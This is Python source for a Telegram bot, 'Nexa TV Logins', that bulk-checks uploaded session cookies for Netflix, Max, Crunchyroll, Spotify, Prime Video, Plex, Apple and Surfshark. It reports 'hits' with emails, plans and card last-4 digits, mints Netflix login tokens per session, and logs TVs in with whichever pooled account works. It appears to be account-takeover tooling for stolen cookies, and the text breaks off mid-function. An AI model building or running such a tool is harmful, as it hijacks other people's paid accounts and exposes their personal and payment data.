"""Netflix Cookie Checker + NF Token bot (Telegram).

What it does
  - Send a cookie file (.txt / .json / .zip / .rar / .7z) and the bot
    checks every Netflix session in it, fast, with ONE progress
    message that gets edited as it runs. When done it sends a
    results .txt (one HIT block per live account, full capture) and
    a cookies .txt (NetflixId= lines, hits only).
  - /nftoken (or the button on /start): send ONE Netflix cookie file
    and the bot mints a fresh nftoken and replies with the 3 login
    links (PC / Phone / TV). The delivered links are never opened
    here — opening one may consume the token.
  - /tvlogin (or the button on /start): send a cookie file to load
    valid accounts, then send the 8-digit code from your TV — the
    bot tries the accounts one by one (GraphQL submit, requests
    only) until one logs the TV in.
  - /maxtv (or the button on /start): same for HBO Max — send a Max
    cookie file (space-separated export) to load the account, then
    send the 6-digit code from your TV. Requests only, via Max's
    Bolt link-device API.
  - /crunchytv (or the button on /start): same for Crunchyroll —
    send a Crunchyroll cookie file to load the account, then send
    the 6-character code from your TV. Requests only, via
    beta-api.crunchyroll.com (etp_rt cookie exchange + /auth/v1/
    device). The code changes every minute or so, so send it fast.
  - /spotify (or the button on /start): send a Spotify cookie file
    (must contain the sp_dc session cookie) and the bot checks the
    session and shows the full capture (Premium/Free, email, name,
    country). Requests only, via open.spotify.com/api/token +
    api.spotify.com/v1/me. TV pairing is NOT possible from the bot
    (spotify.com/pair needs a logged-in browser) — a pair code
    sent here just gets that honest answer.
  - /primevideo (or the button on /start): send a Prime Video
    cookie file (needs the sess-at-main-av session cookie) and the
    bot checks the session and shows the full capture (name, Prime
    membership, country, payment last-4, profiles, devices), then
    send the 6-character code from your TV — the bot logs the TV
    in via Amazon CBL executed on the VPS, where Amazon is
    reachable. Send the code fast, it expires after a few minutes.

Session checking is reused from ~/workspace/netflix-activate/netflix.py
(NetflixClient.check_session / deep_capture, fetch_nftoken /
build_nftoken_links, load_tv2_entrypoint / submit_tv2_code for TV
login). Nothing Netflix is re-implemented here.

Run:
  BOT_TOKEN=... in a .env file next to this script (or as an env var)
  .venv/bin/python bot.py
  --selftest <cookie-file> [--out DIR]   # no Telegram, local check

No token is bundled with this code. Without BOT_TOKEN the bot exits
with a clear message; use --selftest to try the checker offline.
"""

from __future__ import annotations

import argparse
import asyncio
import concurrent.futures
import io
import logging
import os
import shutil
import subprocess
import sys
import tempfile
import time
import zipfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/hatch/workspace/netflix-activate")

import netflix as nfx  # noqa: E402
import checker  # noqa: E402
import cookiefile  # noqa: E402
import tvlogin  # noqa: E402
import maxtv  # noqa: E402
import crunchy  # noqa: E402
import spotify  # noqa: E402
import primevideo  # noqa: E402
import plex  # noqa: E402
import apple  # noqa: E402
import surfshark  # noqa: E402
import uiformat  # noqa: E402
import proxyconf  # noqa: E402
import vpscheck  # noqa: E402

from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update  # noqa: E402
from telegram.ext import (Application, CallbackQueryHandler, CommandHandler,  # noqa: E402
                          ContextTypes, MessageHandler, filters)

log = logging.getLogger("netflix-checker-bot")
logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s %(levelname)s %(message)s")

MODE_CHECK = "check"
MODE_NFTOKEN = "nftoken"
MODE_TVLOGIN = "tvlogin"
MODE_MAXTV = "maxtv"
MODE_CRUNCHY = "crunchy"
MODE_SPOTIFY = "spotify"
MODE_PRIMEVIDEO = "primevideo"
MODE_PLEX = "plex"
MODE_APPLE = "apple"
MODE_SURFSHARK = "surfshark"
MAX_UPLOAD_BYTES = cookiefile.MAX_FILE_BYTES
EDIT_MIN_INTERVAL_S = 1.0
# Per-account wall-clock cap inside a service bulk check: a single
# account whose endpoints never answer (sandbox egress flapping)
# counts as failed after this long instead of holding the whole
# batch at 0% — a timeout is a slow network, never proof the
# account is dead. Apple can legitimately take ~100s (4 requests
# x 20s + the dev-token scrape), so the cap is generous.
SERVICE_CHECK_TIMEOUT_S = 120
# How often a running bulk check re-edits its progress message
# even when no account has finished yet (heartbeat) — the message
# must visibly move (elapsed time) instead of sitting at 0/N.
BULK_HEARTBEAT_INTERVAL_S = 20.0
# The Netflix bulk check gets a FASTER heartbeat: its batch runs
# on the VPS and streams progress, but a 192-batch takes ~1 min —
# at 20s the elapsed timer looks frozen and 1/192 looks stuck.
# At 5s the bar ticks the elapsed time every few seconds even when
# no VPS progress line has arrived yet.
NETFLIX_HEARTBEAT_INTERVAL_S = 5.0
# Backoff between Telegram send retries (progress messages and
# documents) and between progress-edit retries. Tests patch these
# to zeros so retry tests run instantly.
_SEND_RETRY_DELAYS = (1.0, 2.0, 4.0)
_EDIT_RETRY_DELAYS = (0.5, 1.0)
# Live bulk runs, so a second file for the same service while one
# is running gets a "wait" reply instead of two checks clobbering
# each other's stored accounts. Keys are (chat_id, service).
_BULK_RUNNING = {}
# Strong refs to spawned bulk tasks (asyncio drops unreferenced
# tasks); entries are discarded by their done-callback.
_BULK_TASKS = set()
# Telegram's per-message text limit — a capture longer than this
# must go as a file, never truncated silently.
TELEGRAM_MAX_MESSAGE = 4096

# ------------------------------------------------------------------ /start
# Compact "Nexa TV Logins" screen: a short intro + a table of the
# services (one short line each: what it does + the code length).
# The full per-service instructions live in /help (HELP_TEXT).
# The table uses table_block (monospace <pre>) with the service's
# Unicode emoji in the label — a <tg-emoji> tag would be escaped by
# table_block, so the table carries the plain Unicode glyph (one
# per row); the custom premium icon is on the button + in capture
# headers via pe(). All emojis here are single Python chars so the
# table columns stay aligned.
_START_TABLE_ROWS = [
    ("▶ Netflix Check", "Check Netflix cookies"),
    ("🔑 NF Token", "Mint a fresh Netflix token"),
    ("▶ Netflix TV", "Log the TV in — 8-digit code"),
    ("⭐ Max TV", "Log the TV in — 6-digit code"),
    ("🔥 Crunchyroll TV", "Log the TV in — 6-char code"),
    ("🎵 Spotify", "Check Spotify cookies"),
    ("👑 Prime Video", "Log the TV in — 6-char code (VPS)"),
    ("🎬 Plex TV", "Log the TV in — 4-char code"),
    ("📺 Apple TV", "Log the TV in — 4–8-char code"),
    ("🛡 Surfshark", "Check Surfshark cookies + login code"),
]

START_TEXT = (
    "<b>🎬 Nexa TV Logins</b>\n"
    "Check cookies and log TVs in — pick a service below.\n\n"
    "<pre>%s</pre>\n\n"
    "Send /help for the full instructions per service."
    % uiformat.table_block(_START_TABLE_ROWS)
)

HELP_TEXT = (
    "<b>How to use Nexa TV Logins</b>\n\n"
    "<b>Netflix Check</b>\n"
    "Send a cookie file to batch-check it: .txt (Netscape export or "
    "NetflixId lines, one session per line, many sessions per file), "
    ".json (Cookie-Editor / EditThisCookie export), or .zip / .rar / "
    ".7z (archives of the above). Up to 100 MB / 10,000 sessions. "
    "One progress message, then a results file with the full capture "
    "per hit.\n\n"
    "<b>NF Token</b>\n"
    "/nftoken then send a Netflix cookie file — I'll mint a fresh "
    "login token for EVERY session in it and send a results file "
    "with the links (tokens live ~1 hour).\n\n"
    "<b>Netflix TV</b>\n"
    "/tvlogin then send a cookie file (to load valid accounts) and "
    "the 8-digit code from your TV to log the TV in. Max 30 accounts "
    "per code, one progress message, stops at the first account "
    "that works.\n\n"
    "<b>Max TV</b>\n"
    "/maxtv then send a Max cookie file (it must have the st session "
    "cookie) and the 6-digit code from your TV to log the TV in. "
    "Max 30 accounts per code, one progress message, stops at the "
    "first account that works.\n\n"
    "<b>Crunchyroll TV</b>\n"
    "/crunchytv then send a Crunchyroll cookie file (it must have "
    "the etp_rt session cookie) and the 6-character code from your "
    "TV to log the TV in. Max 30 accounts per code, one progress "
    "message, stops at the first account that works. Send the code "
    "fast, the code changes every minute or so.\n\n"
    "<b>Spotify</b>\n"
    "/spotify then send a Spotify cookie file (it must have the "
    "sp_dc session cookie), or a .zip of cookie files, to check the "
    "session and see the full capture (Premium or Free, email, name, "
    "country). TV pairing is not possible from the bot — that needs "
    "a browser at spotify.com/pair.\n\n"
    "<b>Prime Video</b>\n"
    "/primevideo then send a Prime Video cookie file (it must have "
    "the sess-at-main-av session cookie) to check the session and "
    "see the full capture (name, Prime, country, last-4, profiles, "
    "devices), then the 6-character code from your TV to log the TV "
    "in via the VPS. Max 30 accounts per code, one progress "
    "message, stops at the first account that works. Send the code "
    "fast, it expires after a few minutes.\n\n"
    "<b>Plex TV</b>\n"
    "/plex then send a Plex cookie file (it must have the "
    "plex_tv_auth session cookie) — a .zip of cookie files works "
    "too — to check the session and see the full capture "
    "(username, email, Plex Pass plan, devices, servers), then the "
    "4-character code from your TV to log the TV in. Max 30 "
    "accounts per code, one progress message, stops at the first "
    "account that works. Send the code fast, it expires after about "
    "10 minutes.\n\n"
    "<b>Apple TV</b>\n"
    "/appletv then send an Apple cookie file (it must have the "
    "myacinfo session cookie and/or media-user-token) — a .zip of "
    "cookie files works too — to check the session and see the full "
    "capture (Apple ID, Apple TV+ plan, subscriptions, payment), "
    "then the TV activation code (4–8 characters, from "
    "link.apple.com) to log the TV in. Max 30 accounts per code, "
    "one progress message, stops at the first account that works. "
    "Send the code fast, it expires after a few minutes.\n\n"
    "<b>Surfshark</b>\n"
    "/surfshark then send a Surfshark cookie file (it must have "
    "the _sstk / _ssrtk session cookies) — a .zip of cookie files "
    "works too — to check the session and see the full capture "
    "(email, plan, status, expiry, card last-4, devices, orders). "
    "Then send the 6-character DEVICE login code from "
    "my.surfshark.com (open a logged-in Surfshark app → Settings "
    "→ My account → Enter login code) and I'll approve it with the "
    "first live account — the device is then logged in. This is "
    "NOT a TV code; Surfshark is a VPN, there is no TV activation. "
    "Max 3 accounts per code, one progress message. Codes expire "
    "after 5 minutes, send it fast.\n\n"
    "<b>Bulk archives</b>\n"
    "For Max, Crunchyroll, Prime Video, Plex, Apple TV and "
    "Surfshark you can "
    "send a .zip / .rar / .7z of cookie files — I'll check them all, "
    "show free vs premium for every valid account, and send a "
    "results file plus a valid ZIP (premium cookie files + a capture "
    "per account). Only premium / with-plan accounts are added to "
    "the TV login stock.\n\n"
    "Files are checked read-only; nothing is stored after the run."
)


def _load_dotenv(path):
    """Minimal .env reader (KEY=VALUE, # comments, optional quotes)."""
    if not os.path.exists(path):
        return
    try:
        with open(path, encoding="utf-8") as fh:
            for line in fh:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                key, _, value = line.partition("=")
                key, value = key.strip(), value.strip().strip("\"'")
                if key and key not in os.environ:
                    os.environ[key] = value
    except OSError:
        pass


def _get_bot_token():
    _load_dotenv(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                              ".env"))
    return os.environ.get("BOT_TOKEN", "").strip()


# ---------------------------------------------------------------- handlers
# /src is admin-only: only the owner (Mohamad) gets the full source.
# Anyone else is refused, and the source is never sent to them.
ADMIN_USER_ID = 8550198013

# Full source allowlist for /src. Deliberately explicit: .env (bot token),
# .venv, logs, results/cookies files and __pycache__ are NEVER included.
_SRC_FILES = [
    "bot.py", "maxtv.py", "tvlogin.py", "checker.py", "cookiefile.py",
    "crunchy.py", "spotify.py", "primevideo.py", "plex.py",
    "apple.py", "surfshark.py",
    "uiformat.py",
    "proxyconf.py", "vpscheck.py", "vps/run_check.py",
    "README.md",
    "requirements.txt", "run.sh", "watch_nf.sh",
]


def _build_src_zip():
    """Zip the bot's full source in memory (allowlist only).

    Includes the project .py files, README/requirements/run scripts,
    tests/*.py, and netflix.py from ~/workspace/netflix-activate/
    (imported by the bot). Returns (filename, bytes).
    """
    base = os.path.dirname(os.path.abspath(__file__))
    buf = io.BytesIO()
    stamp = time.strftime("%Y%m%d_%H%M%S")
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        for name in _SRC_FILES:
            path = os.path.join(base, name)
            if os.path.isfile(path):
                zf.write(path, arcname=name)
        tests_dir = os.path.join(base, "tests")
        if os.path.isdir(tests_dir):
            for fname in sorted(os.listdir(tests_dir)):
                if fname.endswith(".py"):
                    zf.write(os.path.join(tests_dir, fname),
                             arcname="tests/%s" % fname)
        nfx = "/home/hatch/workspace/netflix-activate/netflix.py"
        if os.path.isfile(nfx):
            zf.write(nfx, arcname="netflix-activate/netflix.py")
    return ("nexaloginn_bot_src_%s.zip" % stamp, buf.getvalue())


async def cmd_src(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    if not user or user.id != ADMIN_USER_ID:
        await _reply_text_retry(update.message,
            "⛔ /src is admin-only.")
        return
    try:
        filename, data = await asyncio.to_thread(_build_src_zip)
    except Exception:
        await _reply_text_retry(update.message,
            "❌ Could not build the source zip — try again.")
        return
    await _reply_document_retry(update.message,
        document=io.BytesIO(data), filename=filename,
        caption="📦 Full source — @NexaLoginn_bot\n"
                "Admin only. Keep the token out of it: .env is not included.")


def _keyboard(is_admin=False):
    """Main menu: related buttons sit 2 per row, short labels.

    Every mode stays reachable (Check, NF Token, Netflix TV,
    Max TV, Crunchyroll TV, Spotify, Prime Video, Plex TV,
    Apple TV, Surfshark) plus Help. The /src button is included
    ONLY for the admin (is_admin) — non-admins never see it (the
    /src command and the mode:src callback still refuse them as
    defense-in-depth).

    ONE emoji per button: the premium icon (icon_custom_emoji_id)
    only, with a plain-text label. Telegram renders the icon AND
    any emoji in the label, so a label emoji would show a second
    glyph. If Telegram drops an icon, the button shows plain text
    — readable, never blank.
    """
    rows = [
        [uiformat.ibtn("Check cookies", "mode:check",
                       slot="search"),
         uiformat.ibtn("NF Token", "mode:nftoken", slot="nftoken")],
        [uiformat.ibtn("Netflix TV", "mode:tvlogin", slot="netflix"),
         uiformat.ibtn("Max TV", "mode:maxtv", slot="maxtv")],
        [uiformat.ibtn("Crunchyroll TV", "mode:crunchy",
                       slot="crunchy"),
         uiformat.ibtn("Spotify", "mode:spotify", slot="spotify")],
        [uiformat.ibtn("Prime Video", "mode:primevideo", slot="prime"),
         uiformat.ibtn("Plex TV", "mode:plex", slot="plex")],
        [uiformat.ibtn("Apple TV", "mode:appletv", slot="appletv"),
         uiformat.ibtn("Surfshark", "mode:surfshark",
                       slot="surfshark")],
    ]
    last_row = [uiformat.ibtn("Help", "mode:help", slot="help")]
    if is_admin:
        last_row.append(uiformat.ibtn("/src", "mode:src",
                                      slot="lock"))
    rows.append(last_row)
    return InlineKeyboardMarkup(rows)


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_CHECK
    user = update.effective_user
    is_admin = bool(user and user.id == ADMIN_USER_ID)
    await _reply_text_retry(update.message,START_TEXT, parse_mode="HTML",
                                    reply_markup=_keyboard(is_admin))


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await _reply_text_retry(update.message,HELP_TEXT, parse_mode="HTML")


async def cmd_nftoken(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_NFTOKEN
    await _reply_text_retry(update.message,
        "🔑 NF Token mode — send ONE Netflix cookie file (.txt / .json /\n"
        ".zip / .rar / .7z) and I'll mint a fresh login token and reply\n"
        "with the PC / Phone / TV links.")


def _tvlogin_intro(context):
    loaded = len(context.user_data.get("valid_accounts") or [])
    if loaded:
        return (
            "📺 TV Login mode — %d valid account(s) already loaded.\n\n"
            "Just send the 8-digit code from your TV (like 6365-4231)\n"
            "and I'll log the TV in with the first account that works."
            % loaded)
    return (
        "📺 TV Login mode — send a cookie file first (.txt / .json /\n"
        ".zip / .rar / .7z) so I have live accounts to try, then send\n"
        "the 8-digit code from your TV (like 6365-4231) and I'll log\n"
        "the TV in with the first account that works.")


async def cmd_tvlogin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_TVLOGIN
    await _reply_text_retry(update.message,_tvlogin_intro(context))


def _maxtv_intro(context):
    loaded = len(context.user_data.get("max_valid_accounts") or [])
    if loaded:
        return (
            "📺 Max TV Login mode — %d valid account(s) already loaded.\n\n"
            "Just send the 6-digit code from your TV (like 477-552)\n"
            "and I'll log the TV in with the first account that works."
            % loaded)
    return (
        "📺 Max TV Login mode — send a Max cookie file first\n"
        "(space-separated export, .txt) so I have a live account to\n"
        "try, then send the 6-digit code from your TV (like 477-552)\n"
        "and I'll log the TV in with the first account that works.")


async def cmd_maxtv(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_MAXTV
    await _reply_text_retry(update.message,_maxtv_intro(context))


def _crunchy_intro(context):
    loaded = len(context.user_data.get("crunchy_valid_accounts") or [])
    if loaded:
        return (
            "📺 Crunchyroll TV Login mode — %d valid account(s) already "
            "loaded.\n\n"
            "Just send the 6-character code from your TV (like QQ9YV2)\n"
            "and I'll log the TV in with the first account that works.\n"
            "Send it fast — the code changes every minute or so."
            % loaded)
    return (
        "📺 Crunchyroll TV Login mode — send a Crunchyroll cookie file\n"
        "first (.txt, Netscape export) so I have a live account to\n"
        "try, then send the 6-character code from your TV (like\n"
        "QQ9YV2) and I'll log the TV in with the first account that\n"
        "works. Send the code fast — it changes every minute or so.")


async def cmd_crunchytv(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_CRUNCHY
    await _reply_text_retry(update.message,_crunchy_intro(context))


def _spotify_intro(context):
    return (
        "🎵 Spotify Check mode — send a Spotify cookie file first\n"
        "(.txt, Netscape export) or a .zip of cookie files — I'll\n"
        "check them all and send a results file. It must contain\n"
        "the `sp_dc` session cookie — export it from a logged-in\n"
        "browser and do NOT log out, or the cookie is invalidated.\n"
        "I'll check the session and show the full capture (Premium\n"
        "or Free, email, name, country).\n\n"
        "TV pairing is not possible from the bot — that needs a\n"
        "browser at spotify.com/pair while logged in.")


async def cmd_spotify(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_SPOTIFY
    await _reply_text_retry(update.message,_spotify_intro(context))


def _primevideo_intro(context):
    return (
        "🎬 Prime Video TV Login mode — send a Prime Video cookie "
        "file\n"
        "first (.txt, Netscape export). It must contain the\n"
        "`sess-at-main-av` session cookie. I'll check the session\n"
        "and show the full capture (name, Prime membership,\n"
        "country, payment last-4, profiles, devices).\n\n"
        "Then send the 6-character code from your TV and I'll log "
        "it in — the code goes through Amazon CBL on the VPS, "
        "where Amazon is reachable. Send the code fast, it expires "
        "after a few minutes.")


async def cmd_primevideo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_PRIMEVIDEO
    await _reply_text_retry(update.message,_primevideo_intro(context))


def _plex_intro(context):
    loaded = len(context.user_data.get("plex_valid_accounts") or [])
    if loaded:
        return (
            "🎬 Plex TV Login mode — %d valid account(s) already "
            "loaded.\n\n"
            "Just send the 4-character code from your TV (like 6N84)\n"
            "and I'll log the TV in with the first account that works.\n"
            "Send it fast — the code expires after about 10 minutes."
            % loaded)
    return (
        "🎬 Plex TV Login mode — send a Plex cookie file first\n"
        "(.txt, Netscape export). It must contain the "
        "`plex_tv_auth` session cookie. I'll check the session\n"
        "and show the full capture (username, email, Plex Pass\n"
        "plan, home members, devices, servers).\n\n"
        "Then send the 4-character code from your TV and I'll log\n"
        "it in with the first account that works. Send the code\n"
        "fast, it expires after about 10 minutes.")


async def cmd_plex(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_PLEX
    await _reply_text_retry(update.message,_plex_intro(context))


def _apple_intro(context):
    """Prompt text for the Apple TV-login mode (accounts loaded?)."""
    loaded = len(context.user_data.get("apple_valid_accounts") or [])
    if loaded:
        return (
            "🍎 Apple TV Login mode — %d valid account(s) already loaded.\n\n"
            "Just send the TV activation code from your TV (4–8 characters, like AB12CD34)\n"
            "and I'll log the TV in with the first account that works. Send it fast — codes expire after a few minutes."
            % loaded)
    return (
        "🍎 Apple TV Login mode — send an Apple cookie file first\n"
        "(.txt, Netscape export). It must contain the `myacinfo` session cookie (and/or `media-user-token`). I'll check the session\n"
        "and show the full capture (Apple ID, Apple TV+ plan, subscriptions, payment).\n\n"
        "Then send the TV activation code from your TV (4–8 characters, from link.apple.com) and I'll log\n"
        "it in with the first account that works. Send the code fast — codes expire after a few minutes.")


async def cmd_appletv(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["mode"] = MODE_APPLE
    await _reply_text_retry(update.message,_apple_intro(context))


async def on_button(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await _safe_answer(query)
    if query.data == "mode:nftoken":
        context.user_data["mode"] = MODE_NFTOKEN
        await _reply_text_retry(query.message,
            "🔑 NF Token mode — send a Netflix cookie file and I'll\n"
            "mint a fresh login token for EVERY session in it (PC /\n"
            "Phone / TV links in a results file).")
    elif query.data == "mode:check":
        context.user_data["mode"] = MODE_CHECK
        await _reply_text_retry(query.message,
            "🎬 Check mode — send a cookie file (.txt / .json / .zip /\n"
            ".rar / .7z) and I'll check every session in it.")
    elif query.data == "mode:tvlogin":
        context.user_data["mode"] = MODE_TVLOGIN
        await _reply_text_retry(query.message,_tvlogin_intro(context))
    elif query.data == "mode:maxtv":
        context.user_data["mode"] = MODE_MAXTV
        await _reply_text_retry(query.message,_maxtv_intro(context))
    elif query.data == "mode:crunchy":
        context.user_data["mode"] = MODE_CRUNCHY
        await _reply_text_retry(query.message,_crunchy_intro(context))
    elif query.data == "mode:spotify":
        context.user_data["mode"] = MODE_SPOTIFY
        await _reply_text_retry(query.message,_spotify_intro(context))
    elif query.data == "mode:primevideo":
        context.user_data["mode"] = MODE_PRIMEVIDEO
        await _reply_text_retry(query.message,_primevideo_intro(context))
    elif query.data == "mode:plex":
        context.user_data["mode"] = MODE_PLEX
        await _reply_text_retry(query.message,_plex_intro(context))
    elif query.data == "mode:appletv":
        context.user_data["mode"] = MODE_APPLE
        await _reply_text_retry(query.message,_apple_intro(context))
    elif query.data == "mode:surfshark":
        context.user_data["mode"] = MODE_SURFSHARK
        await _reply_text_retry(query.message,_surfshark_intro(context))
    elif query.data == "mode:help":
        await _reply_text_retry(query.message,HELP_TEXT, parse_mode="HTML")
    elif query.data == "mode:src":
        user = query.from_user
        if not user or user.id != ADMIN_USER_ID:
            await _reply_text_retry(query.message,"⛔ /src is admin-only.")
            return
        try:
            filename, data = await asyncio.to_thread(_build_src_zip)
        except Exception:
            await _reply_text_retry(query.message,
                "❌ Could not build the source zip — try again.")
            return
        await _reply_document_retry(query.message,
            document=io.BytesIO(data), filename=filename,
            caption="📦 Full source — @NexaLoginn_bot\n"
                    "Admin only. Keep the token out of it: .env is "
                    "not included.")
    elif query.data in ("filter:yes", "filter:no"):
        pending = context.user_data.pop("pending_check", None)
        if not pending:
            await _reply_text_retry(query.message,
                "That file is gone — send it again.")
            return
        await _safe_query_edit(query,
            "✅ Filter %s — starting the check…"
            % ("ON (skipping hits with no plan)"
               if query.data == "filter:yes" else "OFF"))
        await _handle_check(update, context, pending["sessions"],
                            pending["filename"],
                            query.data == "filter:yes")
    elif query.data == "stop":
        flag = context.user_data.get("stop_flag")
        if flag is not None:
            flag[0] = True
        await _safe_answer(query, "Stopping…")


def _fetch_file_bytes(url):
    """GET a Telegram file URL and return its bytes.

    Runs in a thread (blocking httpx). Raises on non-2xx.
    """
    import httpx
    resp = httpx.get(url, timeout=180, follow_redirects=True)
    resp.raise_for_status()
    return bytes(resp.content)


async def _download_document(update: Update):
    """Download the attached document; returns (bytes, filename).

    The file URL must carry the bot token RAW (unencoded). PTB's
    download_as_bytearray() URL-encodes the token (its
    _get_encoded_url quotes the whole path), which turns the
    "hsurr:..." surrogate into "hsurr%3A..." — authd then does not
    recognise it and Telegram answers 404. So the file is fetched
    here with httpx instead, which leaves the ":" in the path alone
    (proven by the bot's own getMe). One retry on a transient failure.
    """
    doc = update.message.document
    if doc.file_size and doc.file_size > MAX_UPLOAD_BYTES:
        raise ValueError("file is too big (max %d MB)"
                         % (MAX_UPLOAD_BYTES // (1024 * 1024)))
    tg_file = await doc.get_file()
    if not tg_file.file_path:
        raise ValueError("Telegram did not return a file path")
    # PTB 22 gives file_path as the FULL download URL already
    # (https://api.telegram.org/file/bot<token>/documents/...), not a
    # relative path — prepending the base URL again doubles it and
    # Telegram answers 404. Use it as-is when it is already a URL.
    # Make sure the surrogate in it is raw (unencoded): "%3A" back to
    # ":" so authd recognises it and swaps in the real token.
    file_path = tg_file.file_path
    if file_path.startswith("http"):
        url = file_path.replace("%3A", ":").replace("%3a", ":")
    else:
        token = _get_bot_token()
        url = "https://api.telegram.org/file/bot%s/%s" % (
            token, file_path)
    last_exc = None
    for _attempt in range(2):
        try:
            data = await asyncio.to_thread(_fetch_file_bytes, url)
            return data, doc.file_name or "cookies.txt"
        except Exception as exc:  # noqa: BLE001 - retry once, then report
            last_exc = exc
            await asyncio.sleep(2)
    raise ValueError("file download failed: %s"
                     % type(last_exc).__name__)


def _store_valid_accounts(context, hits):
    """Keep the hits of a check as the accounts TV login can try.

    Per-chat, in memory only (lost on bot restart — send the file
    again then). Each entry is {"cookies", "capture"}; the cookies
    are needed to submit the TV code on that session.
    """
    context.user_data["valid_accounts"] = [
        {"cookies": dict((hit.get("capture") or {}).get("cookies") or {}),
         "capture": hit.get("capture") or {}}
        for hit in (hits or [])
        if ((hit.get("capture") or {}).get("cookies") or {}).get(
            "NetflixId")]


async def _handle_tvlogin_load(update: Update, context, sessions,
                               filename):
    """TV-login mode: check the uploaded file and keep its hits.

    Same batch check as check mode, but no filter question and no
    result files — the point is only to load live accounts, then the
    user sends the 8-digit TV code.
    """
    total = len(sessions)
    progress_msg = await _reply_text_retry(
        update.message,
        checker.format_progress(0, total, 0, 0, 0), parse_mode="HTML")
    last_edit = [0.0]
    last_text = [""]

    def _on_progress(done, tot, hits, failed, filtered=0):
        now = time.time()
        if done < tot and now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = checker.format_progress(done, tot, hits, failed, filtered)
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.get_event_loop().create_task(
            _safe_edit(progress_msg, text, parse_mode="HTML"))

    result = await checker.run_batch(
        sessions, concurrency=checker.DEFAULT_CONCURRENCY,
        progress_cb=_on_progress)
    hits = result["hits"]
    _store_valid_accounts(context, hits)
    if not hits:
        await _safe_edit(
            progress_msg,
            "❌ No live accounts in that file — all %d sessions are "
            "dead." % result["total"])
        return
    await _safe_edit(
        progress_msg,
        "✅ %d valid account(s) loaded.\n\n"
        "Now send the 8-digit code from your TV and I'll log it in."
        % len(hits))


async def _handle_tvlogin_code(update: Update, context, code):
    """A TV code arrived: try the loaded accounts, one by one."""
    accounts = context.user_data.get("valid_accounts") or []
    if not accounts:
        await _reply_text_retry(update.message,
            tvlogin.format_tv_failure("no_accounts", 0, 0, ""),
            parse_mode="HTML")
        return
    total = min(len(accounts), tvlogin.MAX_ACCOUNTS_PER_CODE)
    progress_msg = await _reply_text_retry(update.message,
        tvlogin.format_tv_progress(0, total, "starting…"),
        parse_mode="HTML")
    loop = asyncio.get_running_loop()
    last_edit = [0.0]
    last_text = [""]

    def _on_progress(tried, tot, label):
        # Runs in the worker thread (try_tv_login runs via
        # to_thread), so edits must be scheduled onto the loop.
        now = time.time()
        if now - last_edit[0] < EDIT_MIN_INTERVAL_S:
            return
        text = tvlogin.format_tv_progress(tried, tot, label)
        if text == last_text[0]:
            return
        last_text[0] = text
        last_edit[0] = now
        asyncio.run_coroutine_threadsafe(
            _safe_edit(progress_msg, text, parse_mode="HTML"), loop)

    result = await asyncio.to_thread(
        tvlogin.try_tv_login, code, accounts, _on_progress)
    if result["ok"]:
        await _safe_edit(
            progress_msg,
            tvlogin.format_tv_success(result["account"],
                                      result["tried"]),
            parse_mode="HTML")
    else:
        await _safe_edit(
            progress_msg,
            tvlogin.format_tv_failure(
                result["verdict"], result["tried"], result["total"],
                result.get("last_detail") or ""),
            parse_mode="HTML")


def _store_max_accounts(context, accounts):
    """Keep Max accounts the TV login can try.

    Per-chat, in memory only (lost on bot restart — send the file
    again then). Each entry is {"cookies", "capture"}.
    """
    context.user_data["max_valid_accounts"] = [
        {"cookies": dict(acc.get("cookies") or {}),
         "capture": acc.get("capture") or {}}
        for acc in (accounts or [])
        if (acc.get("cookies") or {}).get("st")]


async def _handle_maxtv_load(update: Update, context, data, filename):
    """Max TV-login mode: a cookie file or an archive of cookie
    files.

    Single file: the Max cookie file (it must contain the ``st``
    session cookie) is parsed, the session is checked against
    Max's Bolt API, and the account is kept if usable. Archive:
    the members are parsed one by one, only files with an ``st``
    session cookie are kept and checked in bulk (one progress
    message + a results file + a valid ZIP of the premium
    accounts). The "no session" error fires only when NO file has
    a session cookie. Only premium / with-plan accounts are added.
    """
    progress_msg = await _reply_text_retry(
        update.message,
        "📺 Checking your Max session…")
    if _is_archive(data, filename):
        try:
            members = await asyncio.to_thread(
                _extract_archive_members, data, filename)
        except ValueError as exc:
            await _safe_edit(progress_msg, "❌ %s" % exc)
            return
        cfg = _SERVICE_ARCHIVE["max"]
        kept = await asyncio.to_thread(
            _parse_members_for_cookie, members, cfg["parse"],
            cfg["cookies"])
        if not kept:
            await _safe_edit(
                progress_msg,
                uiformat.no_session_card(
                    "Max", cfg["cookie_label"],
                    steps_hint=cfg["no_session_steps"]),
                parse_mode="HTML")
            return
        accounts = [{"cookies": cookies, "capture": {},
                     "name": name, "blob": blob}
                    for name, cookies, blob in kept]
        names = [name for name, _c, _b in kept]
        return await _handle_service_bulk(
            update, context, cfg, accounts, names, filename)
    try:
        cookies = await asyncio.to_thread(
            maxtv.parse_max_cookies_bytes, data)
    except Exception:
        await _safe_edit(progress_msg,
                         "❌ Could not read that file — send a Max\n"
                         "cookie export (.txt, space-separated) again.")
        return
    if not (cookies or {}).get("st"):
        await _safe_edit(
            progress_msg,
            uiformat.no_session_card(
                "Max", "st",
                steps_hint=[
                    "Open Max in your browser while logged in.",
                    "Export the cookies as a space-separated .txt "
                    "export (it must include the `st` session "
                    "cookie).",
                    "Send the exported file here.",
